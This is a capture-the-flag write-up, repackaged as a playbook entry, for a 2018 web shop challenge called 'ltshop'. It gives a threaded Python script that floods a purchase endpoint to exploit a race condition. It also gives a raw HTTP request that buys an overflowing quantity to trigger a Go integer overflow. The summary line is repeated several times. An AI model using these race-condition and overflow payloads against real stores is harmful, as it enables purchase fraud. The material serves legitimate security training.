# Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3ED93E42BC0D4FE9`
> Repository: url/raw-githubusercontent-com-b2ea29ea91
> Original path: https://raw.githubusercontent.com/susers/Writeups/2b7977525e55889777895ac24b38ec87ca923d70/2018/huwang/Web/ltshop/Writeup.md
> Source: https://raw.githubusercontent.com/susers/Writeups/2b7977525e55889777895ac24b38ec87ca923d70/2018/huwang/Web/ltshop/Writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Step 1 利用条件竞争购买20个大辣条 step 2 利用golang的整数溢出漏洞购买 18446744073709551615/5 + 1 个超级大辣条 step 3 购买flag

## Concept

Step 1 利用条件竞争购买20个大辣条 step 2 利用golang的整数溢出漏洞购买 18446744073709551615/5 + 1 个超级大辣条 step 3 购买flag

## Objective

Reproduce the documented solution for Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Steps
- Steps (command 2)

## Tools

burpsuite, python

## Phases

### analysis: Steps

Step 1 利用条件竞争购买20个大辣条 step 2 利用golang的整数溢出漏洞购买 18446744073709551615/5 + 1 个超级大辣条 step 3 购买flag

```python
import time
import requests
import threading

headers = {'Content-Type': 'application/x-www-form-urlencoded',
'Referer': 'http://{target_ip}:31792/home',
'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
'X-Requested-With': 'XMLHttpRequest'}
cookie = {'go_iris_cookie':'e2045b76-f532-4303-ac71-e599de5d7e6a'}
for i in range(0xfffff):
    time.sleep(0.1)

    def AtoB():
        r = requests.post( 'http://{target_ip}:31792/buylt', 
                           headers=headers, 
                           data={'number': 10},
                           cookies=cookie)
        print r.status_code
        print r.text
    threading.Thread(target=AtoB).start()
    threading.Thread(target=AtoB).start()
    threading.Thread(target=AtoB).start()
    threading.Thread(target=AtoB).start()
    threading.Thread(target=AtoB).start()
    threading.Thread(target=AtoB).start()
    threading.Thread(target=AtoB).start()
    threading.Thread(target=AtoB).start()
    threading.Thread(target=AtoB).start()
```

### analysis: Steps (command 2)

Step 1 利用条件竞争购买20个大辣条 step 2 利用golang的整数溢出漏洞购买 18446744073709551615/5 + 1 个超级大辣条 step 3 购买flag

Documented artifact:
POST /buyltw HTTP/1.1
Host: {target_ip}:31358
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.13; rv:45.0) Gecko/20100101 Firefox/45.0
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Referer: http://{target_ip}:31358/home
Content-Length: 26
Cookie: go_iris_cookie=47c3b1ec-45d1-4b19-9bec-025a67e203b6
X-Forwarded-For: 127.0.0.1
Connection: close

number=3689348814741910324

## Source

- Repository: `url/raw-githubusercontent-com-b2ea29ea91`
- Path: `https://raw.githubusercontent.com/susers/Writeups/2b7977525e55889777895ac24b38ec87ca923d70/2018/huwang/Web/ltshop/Writeup.md`
- Commit: ``
- URL: https://raw.githubusercontent.com/susers/Writeups/2b7977525e55889777895ac24b38ec87ca923d70/2018/huwang/Web/ltshop/Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
